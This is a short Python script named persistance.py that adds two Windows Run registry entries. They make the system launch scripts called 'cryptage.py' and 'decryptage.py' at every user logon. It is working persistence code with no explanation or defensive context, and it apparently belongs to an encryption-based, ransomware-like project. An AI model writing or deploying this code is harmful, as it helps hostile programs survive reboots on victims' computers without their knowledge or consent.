# persistance.py
import winreg
import sys
from pathlib import Path

python_exe = sys.executable

def installer_persistance():
    scripts = [
        r".\decryptage.py",
        r".\cryptage.py",
    ]
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    with winreg.OpenKey(
        winreg.HKEY_CURRENT_USER,
        key_path,
        0,
        winreg.KEY_SET_VALUE
    ) as key:
        for i, script in enumerate(scripts, start=1):
            script_path = Path(script).resolve()
            command = f'"{python_exe}" "{script_path}"'
            app_name = f"MonScriptPython{i}"
            winreg.SetValueEx(key, app_name, 0, winreg.REG_SZ, command)
    print("Scripts ajoutés au démarrage avec succès")
